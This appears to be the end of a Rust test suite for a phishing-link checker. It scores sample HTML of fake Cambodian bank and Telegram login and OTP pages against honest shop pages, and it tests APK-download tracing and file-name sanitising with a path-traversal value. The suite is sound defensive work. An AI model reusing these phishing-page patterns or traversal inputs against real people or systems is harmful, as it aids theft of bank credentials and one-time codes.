                "<title>ABA Bank | Verify</title><p>Enter the code we sent</p><input maxlength=1><input maxlength=1><input maxlength=1><input maxlength=1>",
                Level::HighRisk,
            ),
            (
                "<title>Login</title><h1>ABA Bank</h1><input name=phone><input type=password>",
                Level::Suspicious,
            ),
            (
                "<h1><span>ABA</span> <b>Bank</b></h1><input name=phone><input name=pinCode>",
                Level::HighRisk,
            ),
            (
                "<title>Verification</title><h2>ACLEDA Bank</h2><p>Enter the OTP code sent to your phone</p><input name=otp>",
                Level::HighRisk,
            ),
            (
                "<title>Sign in</title><img src=/x.png alt='ABA Bank'><input name=phone><input placeholder='4 digit PIN'>",
                Level::HighRisk,
            ),
            (
                "<title>Sign in</title><img src='/img/wing-logo.png'><input autocomplete=one-time-code>",
                Level::HighRisk,
            ),
            (
                "<title>ផ្ទៀងផ្ទាត់គណនី</title><h1>ធនាគារ អេប៊ីអេ</h1><input name=phone><input name=otp>",
                Level::HighRisk,
            ),
            (
                "<title>ធនាគារ អេប៊ីអេ - ចូលគណនី</title><input name=phone><input placeholder='លេខកូដ PIN'>",
                Level::HighRisk,
            ),
            (
                "<title>ធនាគារ អេប៊ីអេ - ចូលគណនី</title><input name=phone><input placeholder='លេខសម្ងាត់'>",
                Level::Suspicious,
            ),
            (
                "<title>ABA Mobile Banking</title><div id=root></div><script src=/app.js></script>",
                Level::Suspicious,
            ),
            (
                "<title>ABA</title><h1>ABA</h1><input maxlength=1><input maxlength=1><input maxlength=1><input maxlength=1>",
                Level::HighRisk,
            ),
            (
                "<title>ដោះសោគណនី</title><h1>ABA Bank</h1><input placeholder='លេខកូដ ៦ ខ្ទង់'>",
                Level::HighRisk,
            ),
            (
                "<title>Login</title><div class=title>ACLEDA Bank</div><input name=phone><input name=otp>",
                Level::HighRisk,
            ),
            (
                "<title>Login</title><img src=/aba.png><input name=phone><input name=pin>",
                Level::HighRisk,
            ),
            (
                "<title>Telegram Web</title><p>Log in to Telegram by phone number</p><input name=phone><input name=code>",
                Level::HighRisk,
            ),
        ]);
    }

    #[test]
    fn honest_pages_that_name_a_bank_are_not() {
        levels(&[
            (
                "<title>Dara Shop - Login</title><h2>We accept ABA Bank</h2><input name=email><input type=password>",
                Level::NoKnownSignals,
            ),
            (
                "<title>Login</title><h1>Dara Shop</h1><img alt='ABA Bank'><img alt='Wing Bank'><input type=password>",
                Level::NoKnownSignals,
            ),
            (
                "<title>Login</title><h1>Dara Shop</h1><img alt='ABA PayWay'><input type=password>",
                Level::NoKnownSignals,
            ),
            (
                "<title>Login</title><h1>Dara Shop</h1><img alt='ABA Bank'><input type=password>",
                Level::NoKnownSignals,
            ),
            (
                "<title>Checkout</title><h1>Pay with ABA or KHQR</h1><input name=phone><input name=cardNumber>",
                Level::NoKnownSignals,
            ),
            (
                "<title>Brown Rewards</title><p>Enter the code we sent to your phone</p><input name=otp>",
                Level::NoKnownSignals,
            ),
            (
                "<title>ធនាគារ អេស៊ីលីដា ប្រកាសលទ្ធផល</title><p>ព័ត៌មាន</p><input name=q>",
                Level::NoKnownSignals,
            ),
            (
                "<title>Login</title><h1>Welcome back</h1><p>ABA Bank branch opens on street 271</p><input type=password>",
                Level::NoKnownSignals,
            ),
            (
                "<title>Verify</title><img src=/fitgym.png alt='Fit Gym'><img src=/aba.png alt='ABA'><input name=otp>",
                Level::NoKnownSignals,
            ),
            (
                "<title>Login</title><h1>Hot Wing House</h1><img src=/wing.png><input name=phone><input name=otp>",
                Level::NoKnownSignals,
            ),
            (
                "<title>Login</title><img src=/logo.png><div>ABA Bank</div><div>ACLEDA Bank</div><input name=phone><input name=otp>",
                Level::NoKnownSignals,
            ),
        ]);
    }

    #[test]
    fn a_page_only_a_script_draws_is_not_called_read() {
        levels(&[
            (
                "<title>Loading</title><div id=root></div><script src=/app.js></script>",
                Level::CantTell,
            ),
            (
                "<title>Menu</title><p>Rice, soup and noodles, open every day from seven</p><script src=/a.js></script>",
                Level::NoKnownSignals,
            ),
            (
                "<title>Login</title><input type=password><script src=/app.js></script>",
                Level::NoKnownSignals,
            ),
        ]);
    }

    #[test]
    fn a_banks_name_in_the_address_makes_a_secret_field_high_risk() {
        let page = parse_page("<title>Welcome</title><input name=otp>");
        let found = [Signal::Lookalike("ABA")];
        assert_eq!(page_signals(&page, &found), [Signal::BankSecretPage]);
        assert_eq!(page_signals(&page, &[]), []);
        assert_eq!(lookalike_signals("abamobile.cc"), found);
    }

    #[tokio::test]
    async fn only_opened_links_say_where_their_program_is() {
        let (port, _) = site(|path, _| match path {
            "/start" => to("/app.apk"),
            "/app.apk" => http("200 OK", APK, b"MZ"),
            _ => http(
                "200 OK",
                HTML,
                b"<a class=big href='/dl/app.apk'>Download</a>",
            ),
        })
        .await;
        let program = async |checker: &LinkChecker, address: &str| {
            let visited = checker
                .open(Url::parse(address).unwrap(), Visit::Asked)
                .await;
            visited.program.map(|program| program.url.to_string())
        };
        let online = here();
        for (address, found) in [
            (format!("http://a.example:{port}/start"), "app.apk"),
            (format!("http://a.example:{port}/page"), "dl/app.apk"),
        ] {
            let found = format!("http://a.example:{port}/{found}");
            assert_eq!(program(&online, &address).await, Some(found));
            let url = Url::parse(&address).unwrap();
            assert!(online.check_url(url, Visit::No).await.program.is_none());
        }
        let named = format!("http://me:secret@a.example:{port}/app.apk");
        assert_eq!(program(&online, &named).await, None);
        let offline = LinkChecker::offline().unwrap();
        let received = AtomicU64::new(0);
        let app = at(&format!("http://a.example:{port}/app.apk"));
        let file = offline.download(app, MOST, BUDGET, &received).await;
        assert!(file.is_none());
    }

    #[test]
    fn names_of_downloads_keep_their_start_and_their_type() {
        assert_eq!(file_name("a%20b+c&d=e.apk"), "a b+c&d=e.apk");
        assert_eq!(file_name("..%2F..%5Cx%0A%00.apk"), "x.apk");
        let long = file_name(&format!("ABA{}.apk", "a".repeat(5_000)));
        assert!(long.starts_with("ABA") && long.ends_with(".apk"));
        assert_eq!(long.chars().count(), MAX_NAME_CHARS);
        let bare = Url::parse("https://evil.example/").unwrap();
        assert_eq!(name_in_path(&bare), "evil.example");
    }

    #[tokio::test]
    #[ignore = "uses the network"]
    async fn live_official_bank_link() {
        let checker = LinkChecker::new().unwrap();
        let check = checker
            .check(parse_http_url("http://ababank.com").unwrap())
            .await;
        assert!(check.signals.is_empty(), "{:?}", check.signals);
        let Subject::Link(info) = check.subject else {
            panic!("expected a link");
        };
        assert_eq!(info.redirected_to.as_deref(), Some("www.ababank.com"));
        assert!(info.age_days.is_some_and(|days| days > 365 * 20));
    }

    #[test]
    fn parses_rdap_bootstrap_and_registration_date() {
        let bootstrap = br#"{"services": [[["com", "net"], ["http://rdap.example/", "https://rdap.example/v1"]]]}"#;
        let servers = parse_rdap_bootstrap(bootstrap).unwrap();
        assert_eq!(servers["com"].as_str(), "https://rdap.example/v1/");

        let rdap = br#"{"events": [{"eventAction": "last changed", "eventDate": "2025-01-01T00:00:00Z"}, {"eventAction": "registration", "eventDate": "2004-05-25T09:52:16Z"}]}"#;
        assert_eq!(
            registration_date(rdap).unwrap().to_rfc3339(),
            "2004-05-25T09:52:16+00:00"
        );
    }
}
